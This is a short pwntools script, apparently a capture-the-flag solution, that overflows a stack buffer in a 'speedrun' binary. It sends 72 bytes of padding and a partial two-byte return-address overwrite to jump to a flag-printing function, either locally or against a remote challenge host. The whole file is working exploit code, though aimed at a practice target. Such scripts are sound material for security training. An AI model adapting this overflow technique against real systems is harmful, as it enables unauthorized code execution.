from pwn import *
context.binary = elf = ELF('./speedrun')
context.log_level = 'info'

import sys
if len(sys.argv) > 1 and sys.argv[1] == 'remote':
    p = remote('56.10.9.206', 1337)
else:
    p = process('./speedrun')

WIN = 0x12a6  # offset of flag-printing function (open/read/print flag.txt)

p.recvuntil(b'Enter your runner tag: ')
p.sendline(b'speedrunner')
p.recvuntil(b'> ')

payload = b'A'*64 + b'B'*8 + p16(WIN & 0xffff)
p.send(payload)

data = p.recvall(timeout=5)
print(data.decode(errors='replace'))
